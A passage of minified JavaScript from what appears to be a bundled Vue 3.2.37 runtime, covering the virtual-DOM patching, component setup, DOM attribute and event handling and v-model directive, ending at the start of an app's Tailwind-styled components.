      let { patchFlag: N, dynamicChildren: D, slotScopeIds: F } = d;
      F && (_ = _ ? _.concat(F) : F),
        h == null
          ? (n(C, b, v), n(O, b, v), fe(d.children, b, O, y, L, S, _, k))
          : N > 0 && N & 64 && D && h.dynamicChildren
            ? (Le(h.dynamicChildren, D, b, y, L, S, _),
              (d.key != null || (y && d === y.subTree)) && Wa(h, d, !0))
            : $e(h, d, b, O, y, L, S, _, k);
    },
    _t = (h, d, b, v, y, L, S, _, k) => {
      (d.slotScopeIds = _),
        h == null
          ? d.shapeFlag & 512
            ? y.ctx.activate(d, b, v, S, k)
            : Yt(d, b, v, y, L, S, k)
          : be(h, d, k);
    },
    Yt = (h, d, b, v, y, L, S) => {
      const _ = (h.component = A2(h, v, y));
      if ((to(h) && (_.ctx.renderer = ce), S2(_), _.asyncDep)) {
        if ((y && y.registerDep(_, le), !h.el)) {
          const k = (_.subTree = ve(Ye));
          $(null, k, d, b);
        }
        return;
      }
      le(_, h, d, b, y, L, S);
    },
    be = (h, d, b) => {
      const v = (d.component = h.component);
      if (O0(h, d, b))
        if (v.asyncDep && !v.asyncResolved) {
          te(v, d, b);
          return;
        } else (v.next = d), T0(v.update), v.update();
      else (d.el = h.el), (v.vnode = d);
    },
    le = (h, d, b, v, y, L, S) => {
      const _ = () => {
          if (h.isMounted) {
            let { next: O, bu: N, u: D, parent: F, vnode: G } = h,
              ne = O,
              oe;
            Ft(h, !1),
              O ? ((O.el = G.el), te(h, O, S)) : (O = G),
              N && _n(N),
              (oe = O.props && O.props.onVnodeBeforeUpdate) && st(oe, F, O, G),
              Ft(h, !0);
            const he = ko(h),
              et = h.subTree;
            (h.subTree = he),
              M(et, he, g(et.el), P(et), h, y, L),
              (O.el = he.el),
              ne === null && D0(h, he.el),
              D && De(D, y),
              (oe = O.props && O.props.onVnodeUpdated) &&
                De(() => st(oe, F, O, G), y);
          } else {
            let O;
            const { el: N, props: D } = d,
              { bm: F, m: G, parent: ne } = h,
              oe = Or(d);
            if (
              (Ft(h, !1),
              F && _n(F),
              !oe && (O = D && D.onVnodeBeforeMount) && st(O, ne, d),
              Ft(h, !0),
              N && U)
            ) {
              const he = () => {
                (h.subTree = ko(h)), U(N, h.subTree, h, y, null);
              };
              oe
                ? d.type.__asyncLoader().then(() => !h.isUnmounted && he())
                : he();
            } else {
              const he = (h.subTree = ko(h));
              M(null, he, b, v, h, y, L), (d.el = he.el);
            }
            if ((G && De(G, y), !oe && (O = D && D.onVnodeMounted))) {
              const he = d;
              De(() => st(O, ne, he), y);
            }
            (d.shapeFlag & 256 ||
              (ne && Or(ne.vnode) && ne.vnode.shapeFlag & 256)) &&
              h.a &&
              De(h.a, y),
              (h.isMounted = !0),
              (d = b = v = null);
          }
        },
        k = (h.effect = new Pi(_, () => wa(C), h.scope)),
        C = (h.update = () => k.run());
      (C.id = h.uid), Ft(h, !0), C();
    },
    te = (h, d, b) => {
      d.component = h;
      const v = h.vnode.props;
      (h.vnode = d),
        (h.next = null),
        h2(h, d.props, v, b),
        p2(h, d.children, b),
        br(),
        Qn(void 0, h.update),
        wr();
    },
    $e = (h, d, b, v, y, L, S, _, k = !1) => {
      const C = h && h.children,
        O = h ? h.shapeFlag : 0,
        N = d.children,
        { patchFlag: D, shapeFlag: F } = d;
      if (D > 0) {
        if (D & 128) {
          mt(C, N, b, v, y, L, S, _, k);
          return;
        } else if (D & 256) {
          Jt(C, N, b, v, y, L, S, _, k);
          return;
        }
      }
      F & 8
        ? (O & 16 && E(C, y, L), N !== C && u(b, N))
        : O & 16
          ? F & 16
            ? mt(C, N, b, v, y, L, S, _, k)
            : E(C, y, L, !0)
          : (O & 8 && u(b, ""), F & 16 && fe(N, b, v, y, L, S, _, k));
    },
    Jt = (h, d, b, v, y, L, S, _, k) => {
      (h = h || ar), (d = d || ar);
      const C = h.length,
        O = d.length,
        N = Math.min(C, O);
      let D;
      for (D = 0; D < N; D++) {
        const F = (d[D] = k ? It(d[D]) : lt(d[D]));
        M(h[D], F, b, null, y, L, S, _, k);
      }
      C > O ? E(h, y, L, !0, !1, N) : fe(d, b, v, y, L, S, _, k, N);
    },
    mt = (h, d, b, v, y, L, S, _, k) => {
      let C = 0;
      const O = d.length;
      let N = h.length - 1,
        D = O - 1;
      for (; C <= N && C <= D; ) {
        const F = h[C],
          G = (d[C] = k ? It(d[C]) : lt(d[C]));
        if ($t(F, G)) M(F, G, b, null, y, L, S, _, k);
        else break;
        C++;
      }
      for (; C <= N && C <= D; ) {
        const F = h[N],
          G = (d[D] = k ? It(d[D]) : lt(d[D]));
        if ($t(F, G)) M(F, G, b, null, y, L, S, _, k);
        else break;
        N--, D--;
      }
      if (C > N) {
        if (C <= D) {
          const F = D + 1,
            G = F < O ? d[F].el : v;
          for (; C <= D; )
            M(null, (d[C] = k ? It(d[C]) : lt(d[C])), b, G, y, L, S, _, k), C++;
        }
      } else if (C > D) for (; C <= N; ) Ke(h[C], y, L, !0), C++;
      else {
        const F = C,
          G = C,
          ne = new Map();
        for (C = G; C <= D; C++) {
          const ze = (d[C] = k ? It(d[C]) : lt(d[C]));
          ze.key != null && ne.set(ze.key, C);
        }
        let oe,
          he = 0;
        const et = D - G + 1;
        let Qt = !1,
          _s = 0;
        const Lr = new Array(et);
        for (C = 0; C < et; C++) Lr[C] = 0;
        for (C = F; C <= N; C++) {
          const ze = h[C];
          if (he >= et) {
            Ke(ze, y, L, !0);
            continue;
          }
          let it;
          if (ze.key != null) it = ne.get(ze.key);
          else
            for (oe = G; oe <= D; oe++)
              if (Lr[oe - G] === 0 && $t(ze, d[oe])) {
                it = oe;
                break;
              }
          it === void 0
            ? Ke(ze, y, L, !0)
            : ((Lr[it - G] = C + 1),
              it >= _s ? (_s = it) : (Qt = !0),
              M(ze, d[it], b, null, y, L, S, _, k),
              he++);
        }
        const Ls = Qt ? y2(Lr) : ar;
        for (oe = Ls.length - 1, C = et - 1; C >= 0; C--) {
          const ze = G + C,
            it = d[ze],
            ks = ze + 1 < O ? d[ze + 1].el : v;
          Lr[C] === 0
            ? M(null, it, b, ks, y, L, S, _, k)
            : Qt && (oe < 0 || C !== Ls[oe] ? ot(it, b, ks, 2) : oe--);
        }
      }
    },
    ot = (h, d, b, v, y = null) => {
      const { el: L, type: S, transition: _, children: k, shapeFlag: C } = h;
      if (C & 6) {
        ot(h.component.subTree, d, b, v);
        return;
      }
      if (C & 128) {
        h.suspense.move(d, b, v);
        return;
      }
      if (C & 64) {
        S.move(h, d, b, ce);
        return;
      }
      if (S === Fe) {
        n(L, d, b);
        for (let N = 0; N < k.length; N++) ot(k[N], d, b, v);
        n(h.anchor, d, b);
        return;
      }
      if (S === En) {
        X(h, d, b);
        return;
      }
      if (v !== 2 && C & 1 && _)
        if (v === 0) _.beforeEnter(L), n(L, d, b), De(() => _.enter(L), y);
        else {
          const { leave: N, delayLeave: D, afterLeave: F } = _,
            G = () => n(L, d, b),
            ne = () => {
              N(L, () => {
                G(), F && F();
              });
            };
          D ? D(L, G, ne) : ne();
        }
      else n(L, d, b);
    },
    Ke = (h, d, b, v = !1, y = !1) => {
      const {
        type: L,
        props: S,
        ref: _,
        children: k,
        dynamicChildren: C,
        shapeFlag: O,
        patchFlag: N,
        dirs: D,
      } = h;
      if ((_ != null && ii(_, null, b, h, !0), O & 256)) {
        d.ctx.deactivate(h);
        return;
      }
      const F = O & 1 && D,
        G = !Or(h);
      let ne;
      if ((G && (ne = S && S.onVnodeBeforeUnmount) && st(ne, d, h), O & 6))
        R(h.component, b, v);
      else {
        if (O & 128) {
          h.suspense.unmount(b, v);
          return;
        }
        F && Bt(h, null, d, "beforeUnmount"),
          O & 64
            ? h.type.remove(h, d, b, y, ce, v)
            : C && (L !== Fe || (N > 0 && N & 64))
              ? E(C, d, b, !1, !0)
              : ((L === Fe && N & 384) || (!y && O & 16)) && E(k, d, b),
          v && _o(h);
      }
      ((G && (ne = S && S.onVnodeUnmounted)) || F) &&
        De(() => {
          ne && st(ne, d, h), F && Bt(h, null, d, "unmounted");
        }, b);
    },
    _o = (h) => {
      const { type: d, el: b, anchor: v, transition: y } = h;
      if (d === Fe) {
        w(b, v);
        return;
      }
      if (d === En) {
        ge(h);
        return;
      }
      const L = () => {
        o(b), y && !y.persisted && y.afterLeave && y.afterLeave();
      };
      if (h.shapeFlag & 1 && y && !y.persisted) {
        const { leave: S, delayLeave: _ } = y,
          k = () => S(b, L);
        _ ? _(h.el, L, k) : k();
      } else L();
    },
    w = (h, d) => {
      let b;
      for (; h !== d; ) (b = m(h)), o(h), (h = b);
      o(d);
    },
    R = (h, d, b) => {
      const { bum: v, scope: y, update: L, subTree: S, um: _ } = h;
      v && _n(v),
        y.stop(),
        L && ((L.active = !1), Ke(S, h, d, b)),
        _ && De(_, d),
        De(() => {
          h.isUnmounted = !0;
        }, d),
        d &&
          d.pendingBranch &&
          !d.isUnmounted &&
          h.asyncDep &&
          !h.asyncResolved &&
          h.suspenseId === d.pendingId &&
          (d.deps--, d.deps === 0 && d.resolve());
    },
    E = (h, d, b, v = !1, y = !1, L = 0) => {
      for (let S = L; S < h.length; S++) Ke(h[S], d, b, v, y);
    },
    P = (h) =>
      h.shapeFlag & 6
        ? P(h.component.subTree)
        : h.shapeFlag & 128
          ? h.suspense.next()
          : m(h.anchor || h.el),
    re = (h, d, b) => {
      h == null
        ? d._vnode && Ke(d._vnode, null, null, !0)
        : M(d._vnode || null, h, d, null, null, null, b),
        xa(),
        (d._vnode = h);
    },
    ce = {
      p: M,
      um: Ke,
      m: ot,
      r: _o,
      mt: Yt,
      mc: fe,
      pc: $e,
      pbc: Le,
      n: P,
      o: e,
    };
  let V, U;
  return (
    t && ([V, U] = t(ce)), { render: re, hydrate: V, createApp: m2(re, V) }
  );
}
function Ft({ effect: e, update: t }, r) {
  e.allowRecurse = t.allowRecurse = r;
}
function Wa(e, t, r = !1) {
  const n = e.children,
    o = t.children;
  if (H(n) && H(o))
    for (let i = 0; i < n.length; i++) {
      const a = n[i];
      let l = o[i];
      l.shapeFlag & 1 &&
        !l.dynamicChildren &&
        ((l.patchFlag <= 0 || l.patchFlag === 32) &&
          ((l = o[i] = It(o[i])), (l.el = a.el)),
        r || Wa(a, l));
    }
}
function y2(e) {
  const t = e.slice(),
    r = [0];
  let n, o, i, a, l;
  const c = e.length;
  for (n = 0; n < c; n++) {
    const f = e[n];
    if (f !== 0) {
      if (((o = r[r.length - 1]), e[o] < f)) {
        (t[n] = o), r.push(n);
        continue;
      }
      for (i = 0, a = r.length - 1; i < a; )
        (l = (i + a) >> 1), e[r[l]] < f ? (i = l + 1) : (a = l);
      f < e[r[i]] && (i > 0 && (t[n] = r[i - 1]), (r[i] = n));
    }
  }
  for (i = r.length, a = r[i - 1]; i-- > 0; ) (r[i] = a), (a = t[a]);
  return r;
}
const v2 = (e) => e.__isTeleport,
  Fe = Symbol(void 0),
  Ui = Symbol(void 0),
  Ye = Symbol(void 0),
  En = Symbol(void 0),
  Dr = [];
let rt = null;
function ee(e = !1) {
  Dr.push((rt = e ? null : []));
}
function x2() {
  Dr.pop(), (rt = Dr[Dr.length - 1] || null);
}
let Wr = 1;
function qs(e) {
  Wr += e;
}
function Ka(e) {
  return (
    (e.dynamicChildren = Wr > 0 ? rt || ar : null),
    x2(),
    Wr > 0 && rt && rt.push(e),
    e
  );
}
function ue(e, t, r, n, o, i) {
  return Ka(p(e, t, r, n, o, i, !0));
}
function Vi(e, t, r, n, o) {
  return Ka(ve(e, t, r, n, o, !0));
}
function Rn(e) {
  return e ? e.__v_isVNode === !0 : !1;
}
function $t(e, t) {
  return e.type === t.type && e.key === t.key;
}
const no = "__vInternal",
  Za = ({ key: e }) => (e != null ? e : null),
  An = ({ ref: e, ref_key: t, ref_for: r }) =>
    e != null
      ? xe(e) || Se(e) || z(e)
        ? { i: Te, r: e, k: t, f: !!r }
        : e
      : null;
function p(
  e,
  t = null,
  r = null,
  n = 0,
  o = null,
  i = e === Fe ? 0 : 1,
  a = !1,
  l = !1,
) {
  const c = {
    __v_isVNode: !0,
    __v_skip: !0,
    type: e,
    props: t,
    key: t && Za(t),
    ref: t && An(t),
    scopeId: La,
    slotScopeIds: null,
    children: r,
    component: null,
    suspense: null,
    ssContent: null,
    ssFallback: null,
    dirs: null,
    transition: null,
    el: null,
    anchor: null,
    target: null,
    targetAnchor: null,
    staticCount: 0,
    shapeFlag: i,
    patchFlag: n,
    dynamicProps: o,
    dynamicChildren: null,
    appContext: null,
  };
  return (
    l
      ? (Ki(c, r), i & 128 && e.normalize(c))
      : r && (c.shapeFlag |= xe(r) ? 8 : 16),
    Wr > 0 &&
      !a &&
      rt &&
      (c.patchFlag > 0 || i & 6) &&
      c.patchFlag !== 32 &&
      rt.push(c),
    c
  );
}
const ve = C2;
function C2(e, t = null, r = null, n = 0, o = null, i = !1) {
  if (((!e || e === e2) && (e = Ye), Rn(e))) {
    const l = Pt(e, t, !0);
    return (
      r && Ki(l, r),
      Wr > 0 &&
        !i &&
        rt &&
        (l.shapeFlag & 6 ? (rt[rt.indexOf(e)] = l) : rt.push(l)),
      (l.patchFlag |= -2),
      l
    );
  }
  if ((j2(e) && (e = e.__vccOpts), t)) {
    t = _2(t);
    let { class: l, style: c } = t;
    l && !xe(l) && (t.class = qe(l)),
      we(c) && (fa(c) && !H(c) && (c = Re({}, c)), (t.style = Si(c)));
  }
  const a = xe(e) ? 1 : B0(e) ? 128 : v2(e) ? 64 : we(e) ? 4 : z(e) ? 2 : 0;
  return p(e, t, r, n, o, a, i, !0);
}
function _2(e) {
  return e ? (fa(e) || no in e ? Re({}, e) : e) : null;
}
function Pt(e, t, r = !1) {
  const { props: n, ref: o, patchFlag: i, children: a } = e,
    l = t ? L2(n || {}, t) : n;
  return {
    __v_isVNode: !0,
    __v_skip: !0,
    type: e.type,
    props: l,
    key: l && Za(l),
    ref:
      t && t.ref ? (r && o ? (H(o) ? o.concat(An(t)) : [o, An(t)]) : An(t)) : o,
    scopeId: e.scopeId,
    slotScopeIds: e.slotScopeIds,
    children: a,
    target: e.target,
    targetAnchor: e.targetAnchor,
    staticCount: e.staticCount,
    shapeFlag: e.shapeFlag,
    patchFlag: t && e.type !== Fe ? (i === -1 ? 16 : i | 16) : i,
    dynamicProps: e.dynamicProps,
    dynamicChildren: e.dynamicChildren,
    appContext: e.appContext,
    dirs: e.dirs,
    transition: e.transition,
    component: e.component,
    suspense: e.suspense,
    ssContent: e.ssContent && Pt(e.ssContent),
    ssFallback: e.ssFallback && Pt(e.ssFallback),
    el: e.el,
    anchor: e.anchor,
  };
}
function Wi(e = " ", t = 0) {
  return ve(Ui, null, e, t);
}
function J(e, t) {
  const r = ve(En, null, e);
  return (r.staticCount = t), r;
}
function Pe(e = "", t = !1) {
  return t ? (ee(), Vi(Ye, null, e)) : ve(Ye, null, e);
}
function lt(e) {
  return e == null || typeof e == "boolean"
    ? ve(Ye)
    : H(e)
      ? ve(Fe, null, e.slice())
      : typeof e == "object"
        ? It(e)
        : ve(Ui, null, String(e));
}
function It(e) {
  return e.el === null || e.memo ? e : Pt(e);
}
function Ki(e, t) {
  let r = 0;
  const { shapeFlag: n } = e;
  if (t == null) t = null;
  else if (H(t)) r = 16;
  else if (typeof t == "object")
    if (n & 65) {
      const o = t.default;
      o && (o._c && (o._d = !1), Ki(e, o()), o._c && (o._d = !0));
      return;
    } else {
      r = 32;
      const o = t._;
      !o && !(no in t)
        ? (t._ctx = Te)
        : o === 3 &&
          Te &&
          (Te.slots._ === 1 ? (t._ = 1) : ((t._ = 2), (e.patchFlag |= 1024)));
    }
  else
    z(t)
      ? ((t = { default: t, _ctx: Te }), (r = 32))
      : ((t = String(t)), n & 64 ? ((r = 16), (t = [Wi(t)])) : (r = 8));
  (e.children = t), (e.shapeFlag |= r);
}
function L2(...e) {
  const t = {};
  for (let r = 0; r < e.length; r++) {
    const n = e[r];
    for (const o in n)
      if (o === "class")
        t.class !== n.class && (t.class = qe([t.class, n.class]));
      else if (o === "style") t.style = Si([t.style, n.style]);
      else if (Zn(o)) {
        const i = t[o],
          a = n[o];
        a &&
          i !== a &&
          !(H(i) && i.includes(a)) &&
          (t[o] = i ? [].concat(i, a) : a);
      } else o !== "" && (t[o] = n[o]);
  }
  return t;
}
function st(e, t, r, n = null) {
  Xe(e, t, 7, [r, n]);
}
const k2 = Va();
let E2 = 0;
function A2(e, t, r) {
  const n = e.type,
    o = (t ? t.appContext : e.appContext) || k2,
    i = {
      uid: E2++,
      vnode: e,
      type: n,
      parent: t,
      appContext: o,
      root: null,
      next: null,
      subTree: null,
      effect: null,
      update: null,
      scope: new qc(!0),
      render: null,
      proxy: null,
      exposed: null,
      exposeProxy: null,
      withProxy: null,
      provides: t ? t.provides : Object.create(o.provides),
      accessCache: null,
      renderCache: [],
      components: null,
      directives: null,
      propsOptions: Ha(n, o),
      emitsOptions: _a(n, o),
      emit: null,
      emitted: null,
      propsDefaults: ae,
      inheritAttrs: n.inheritAttrs,
      ctx: ae,
      data: ae,
      props: ae,
      attrs: ae,
      slots: ae,
      refs: ae,
      setupState: ae,
      setupContext: null,
      suspense: r,
      suspenseId: r ? r.pendingId : 0,
      asyncDep: null,
      asyncResolved: !1,
      isMounted: !1,
      isUnmounted: !1,
      isDeactivated: !1,
      bc: null,
      c: null,
      bm: null,
      m: null,
      bu: null,
      u: null,
      um: null,
      bum: null,
      da: null,
      a: null,
      rtg: null,
      rtc: null,
      ec: null,
      sp: null,
    };
  return (
    (i.ctx = { _: i }),
    (i.root = t ? t.root : i),
    (i.emit = R0.bind(null, i)),
    e.ce && e.ce(i),
    i
  );
}
let ye = null;
const I2 = () => ye || Te,
  dr = (e) => {
    (ye = e), e.scope.on();
  },
  Zt = () => {
    ye && ye.scope.off(), (ye = null);
  };
function qa(e) {
  return e.vnode.shapeFlag & 4;
}
let Kr = !1;
function S2(e, t = !1) {
  Kr = t;
  const { props: r, children: n } = e.vnode,
    o = qa(e);
  f2(e, r, o, t), d2(e, n);
  const i = o ? T2(e, t) : void 0;
  return (Kr = !1), i;
}
function T2(e, t) {
  const r = e.type;
  (e.accessCache = Object.create(null)), (e.proxy = ha(new Proxy(e.ctx, o2)));
  const { setup: n } = r;
  if (n) {
    const o = (e.setupContext = n.length > 1 ? N2(e) : null);
    dr(e), br();
    const i = Mt(n, e, 0, [e.props, o]);
    if ((wr(), Zt(), X1(i))) {
      if ((i.then(Zt, Zt), t))
        return i
          .then((a) => {
            Gs(e, a, t);
          })
          .catch((a) => {
            Jn(a, e, 0);
          });
      e.asyncDep = i;
    } else Gs(e, i, t);
  } else Ga(e, t);
}
function Gs(e, t, r) {
  z(t)
    ? e.type.__ssrInlineRender
      ? (e.ssrRender = t)
      : (e.render = t)
    : we(t) && (e.setupState = ga(t)),
    Ga(e, r);
}
let Xs;
function Ga(e, t, r) {
  const n = e.type;
  if (!e.render) {
    if (!t && Xs && !n.render) {
      const o = n.template;
      if (o) {
        const { isCustomElement: i, compilerOptions: a } = e.appContext.config,
          { delimiters: l, compilerOptions: c } = n,
          f = Re(Re({ isCustomElement: i, delimiters: l }, a), c);
        n.render = Xs(o, f);
      }
    }
    e.render = n.render || nt;
  }
  dr(e), br(), i2(e), wr(), Zt();
}
function M2(e) {
  return new Proxy(e.attrs, {
    get(t, r) {
      return We(e, "get", "$attrs"), t[r];
    },
  });
}
function N2(e) {
  const t = (n) => {
    e.exposed = n || {};
  };
  let r;
  return {
    get attrs() {
      return r || (r = M2(e));
    },
    slots: e.slots,
    emit: e.emit,
    expose: t,
  };
}
function oo(e) {
  if (e.exposed)
    return (
      e.exposeProxy ||
      (e.exposeProxy = new Proxy(ga(ha(e.exposed)), {
        get(t, r) {
          if (r in t) return t[r];
          if (r in Mn) return Mn[r](e);
        },
      }))
    );
}
function R2(e, t = !0) {
  return z(e) ? e.displayName || e.name : e.name || (t && e.__name);
}
function j2(e) {
  return z(e) && "__vccOpts" in e;
}
const ct = (e, t) => A0(e, t, Kr);
function Xa(e, t, r) {
  const n = arguments.length;
  return n === 2
    ? we(t) && !H(t)
      ? Rn(t)
        ? ve(e, null, [t])
        : ve(e, t)
      : ve(e, null, t)
    : (n > 3
        ? (r = Array.prototype.slice.call(arguments, 2))
        : n === 3 && Rn(r) && (r = [r]),
      ve(e, t, r));
}
const P2 = "3.2.37",
  O2 = "http://www.w3.org/2000/svg",
  zt = typeof document != "undefined" ? document : null,
  Ys = zt && zt.createElement("template"),
  D2 = {
    insert: (e, t, r) => {
      t.insertBefore(e, r || null);
    },
    remove: (e) => {
      const t = e.parentNode;
      t && t.removeChild(e);
    },
    createElement: (e, t, r, n) => {
      const o = t
        ? zt.createElementNS(O2, e)
        : zt.createElement(e, r ? { is: r } : void 0);
      return (
        e === "select" &&
          n &&
          n.multiple != null &&
          o.setAttribute("multiple", n.multiple),
        o
      );
    },
    createText: (e) => zt.createTextNode(e),
    createComment: (e) => zt.createComment(e),
    setText: (e, t) => {
      e.nodeValue = t;
    },
    setElementText: (e, t) => {
      e.textContent = t;
    },
    parentNode: (e) => e.parentNode,
    nextSibling: (e) => e.nextSibling,
    querySelector: (e) => zt.querySelector(e),
    setScopeId(e, t) {
      e.setAttribute(t, "");
    },
    cloneNode(e) {
      const t = e.cloneNode(!0);
      return "_value" in e && (t._value = e._value), t;
    },
    insertStaticContent(e, t, r, n, o, i) {
      const a = r ? r.previousSibling : t.lastChild;
      if (o && (o === i || o.nextSibling))
        for (
          ;
          t.insertBefore(o.cloneNode(!0), r),
            !(o === i || !(o = o.nextSibling));

        );
      else {
        Ys.innerHTML = n ? `<svg>${e}</svg>` : e;
        const l = Ys.content;
        if (n) {
          const c = l.firstChild;
          for (; c.firstChild; ) l.appendChild(c.firstChild);
          l.removeChild(c);
        }
        t.insertBefore(l, r);
      }
      return [
        a ? a.nextSibling : t.firstChild,
        r ? r.previousSibling : t.lastChild,
      ];
    },
  };
function B2(e, t, r) {
  const n = e._vtc;
  n && (t = (t ? [t, ...n] : [...n]).join(" ")),
    t == null
      ? e.removeAttribute("class")
      : r
        ? e.setAttribute("class", t)
        : (e.className = t);
}
function F2(e, t, r) {
  const n = e.style,
    o = xe(r);
  if (r && !o) {
    for (const i in r) si(n, i, r[i]);
    if (t && !xe(t)) for (const i in t) r[i] == null && si(n, i, "");
  } else {
    const i = n.display;
    o ? t !== r && (n.cssText = r) : t && e.removeAttribute("style"),
      "_vod" in e && (n.display = i);
  }
}
const Js = /\s*!important$/;
function si(e, t, r) {
  if (H(r)) r.forEach((n) => si(e, t, n));
  else if ((r == null && (r = ""), t.startsWith("--"))) e.setProperty(t, r);
  else {
    const n = H2(e, t);
    Js.test(r)
      ? e.setProperty(mr(n), r.replace(Js, ""), "important")
      : (e[n] = r);
  }
}
const Qs = ["Webkit", "Moz", "ms"],
  Ao = {};
function H2(e, t) {
  const r = Ao[t];
  if (r) return r;
  let n = pt(t);
  if (n !== "filter" && n in e) return (Ao[t] = n);
  n = Xn(n);
  for (let o = 0; o < Qs.length; o++) {
    const i = Qs[o] + n;
    if (i in e) return (Ao[t] = i);
  }
  return t;
}
const e1 = "http://www.w3.org/1999/xlink";
function $2(e, t, r, n, o) {
  if (n && t.startsWith("xlink:"))
    r == null
      ? e.removeAttributeNS(e1, t.slice(6, t.length))
      : e.setAttributeNS(e1, t, r);
  else {
    const i = Dc(t);
    r == null || (i && !Z1(r))
      ? e.removeAttribute(t)
      : e.setAttribute(t, i ? "" : r);
  }
}
function z2(e, t, r, n, o, i, a) {
  if (t === "innerHTML" || t === "textContent") {
    n && a(n, o, i), (e[t] = r == null ? "" : r);
    return;
  }
  if (t === "value" && e.tagName !== "PROGRESS" && !e.tagName.includes("-")) {
    e._value = r;
    const c = r == null ? "" : r;
    (e.value !== c || e.tagName === "OPTION") && (e.value = c),
      r == null && e.removeAttribute(t);
    return;
  }
  let l = !1;
  if (r === "" || r == null) {
    const c = typeof e[t];
    c === "boolean"
      ? (r = Z1(r))
      : r == null && c === "string"
        ? ((r = ""), (l = !0))
        : c === "number" && ((r = 0), (l = !0));
  }
  try {
    e[t] = r;
  } catch {}
  l && e.removeAttribute(t);
}
const [Ya, U2] = (() => {
  let e = Date.now,
    t = !1;
  if (typeof window != "undefined") {
    Date.now() > document.createEvent("Event").timeStamp &&
      (e = performance.now.bind(performance));
    const r = navigator.userAgent.match(/firefox\/(\d+)/i);
    t = !!(r && Number(r[1]) <= 53);
  }
  return [e, t];
})();
let ai = 0;
const V2 = Promise.resolve(),
  W2 = () => {
    ai = 0;
  },
  K2 = () => ai || (V2.then(W2), (ai = Ya()));
function or(e, t, r, n) {
  e.addEventListener(t, r, n);
}
function Z2(e, t, r, n) {
  e.removeEventListener(t, r, n);
}
function q2(e, t, r, n, o = null) {
  const i = e._vei || (e._vei = {}),
    a = i[t];
  if (n && a) a.value = n;
  else {
    const [l, c] = G2(t);
    if (n) {
      const f = (i[t] = X2(n, o));
      or(e, l, f, c);
    } else a && (Z2(e, l, a, c), (i[t] = void 0));
  }
}
const t1 = /(?:Once|Passive|Capture)$/;
function G2(e) {
  let t;
  if (t1.test(e)) {
    t = {};
    let r;
    for (; (r = e.match(t1)); )
      (e = e.slice(0, e.length - r[0].length)), (t[r[0].toLowerCase()] = !0);
  }
  return [mr(e.slice(2)), t];
}
function X2(e, t) {
  const r = (n) => {
    const o = n.timeStamp || Ya();
    (U2 || o >= r.attached - 1) && Xe(Y2(n, r.value), t, 5, [n]);
  };
  return (r.value = e), (r.attached = K2()), r;
}
function Y2(e, t) {
  if (H(t)) {
    const r = e.stopImmediatePropagation;
    return (
      (e.stopImmediatePropagation = () => {
        r.call(e), (e._stopped = !0);
      }),
      t.map((n) => (o) => !o._stopped && n && n(o))
    );
  } else return t;
}
const r1 = /^on[a-z]/,
  J2 = (e, t, r, n, o = !1, i, a, l, c) => {
    t === "class"
      ? B2(e, n, o)
      : t === "style"
        ? F2(e, r, n)
        : Zn(t)
          ? Ti(t) || q2(e, t, r, n, a)
          : (
                t[0] === "."
                  ? ((t = t.slice(1)), !0)
                  : t[0] === "^"
                    ? ((t = t.slice(1)), !1)
                    : Q2(e, t, n, o)
              )
            ? z2(e, t, n, i, a, l, c)
            : (t === "true-value"
                ? (e._trueValue = n)
                : t === "false-value" && (e._falseValue = n),
              $2(e, t, n, o));
  };
function Q2(e, t, r, n) {
  return n
    ? !!(
        t === "innerHTML" ||
        t === "textContent" ||
        (t in e && r1.test(t) && z(r))
      )
    : t === "spellcheck" ||
        t === "draggable" ||
        t === "translate" ||
        t === "form" ||
        (t === "list" && e.tagName === "INPUT") ||
        (t === "type" && e.tagName === "TEXTAREA") ||
        (r1.test(t) && xe(r))
      ? !1
      : t in e;
}
const e3 = {
  name: String,
  type: String,
  css: { type: Boolean, default: !0 },
  duration: [String, Number, Object],
  enterFromClass: String,
  enterActiveClass: String,
  enterToClass: String,
  appearFromClass: String,
  appearActiveClass: String,
  appearToClass: String,
  leaveFromClass: String,
  leaveActiveClass: String,
  leaveToClass: String,
};
U0.props;
const n1 = (e) => {
  const t = e.props["onUpdate:modelValue"] || !1;
  return H(t) ? (r) => _n(t, r) : t;
};
function t3(e) {
  e.target.composing = !0;
}
function o1(e) {
  const t = e.target;
  t.composing && ((t.composing = !1), t.dispatchEvent(new Event("input")));
}
const bn = {
    created(e, { modifiers: { lazy: t, trim: r, number: n } }, o) {
      e._assign = n1(o);
      const i = n || (o.props && o.props.type === "number");
      or(e, t ? "change" : "input", (a) => {
        if (a.target.composing) return;
        let l = e.value;
        r && (l = l.trim()), i && (l = Vo(l)), e._assign(l);
      }),
        r &&
          or(e, "change", () => {
            e.value = e.value.trim();
          }),
        t ||
          (or(e, "compositionstart", t3),
          or(e, "compositionend", o1),
          or(e, "change", o1));
    },
    mounted(e, { value: t }) {
      e.value = t == null ? "" : t;
    },
    beforeUpdate(
      e,
      { value: t, modifiers: { lazy: r, trim: n, number: o } },
      i,
    ) {
      if (
        ((e._assign = n1(i)),
        e.composing ||
          (document.activeElement === e &&
            e.type !== "range" &&
            (r ||
              (n && e.value.trim() === t) ||
              ((o || e.type === "number") && Vo(e.value) === t))))
      )
        return;
      const a = t == null ? "" : t;
      e.value !== a && (e.value = a);
    },
  },
  r3 = Re({ patchProp: J2 }, D2);
let i1;
function n3() {
  return i1 || (i1 = b2(r3));
}
const o3 = (...e) => {
  const t = n3().createApp(...e),
    { mount: r } = t;
  return (
    (t.mount = (n) => {
      const o = i3(n);
      if (!o) return;
      const i = t._component;
      !z(i) && !i.render && !i.template && (i.template = o.innerHTML),
        (o.innerHTML = "");
      const a = r(o, !1, o instanceof SVGElement);
      return (
        o instanceof Element &&
          (o.removeAttribute("v-cloak"), o.setAttribute("data-v-app", "")),
        a
      );
    }),
    t
  );
};
function i3(e) {
  return xe(e) ? document.querySelector(e) : e;
}
var Xt = (e, t) => {
  const r = e.__vccOpts || e;
  for (const [n, o] of t) r[n] = o;
  return r;
};
const s3 = {},
  a3 = { class: "bg-[#1a3433]" },
  l3 = {
    class:
      "container mx-auto p-4 text-white grid grid-cols-1 gap-x-32 gap-y-8 py-16 md:grid-cols-2 lg:gap-x-60 2xl:gap-x-80",
  },
  c3 = J(
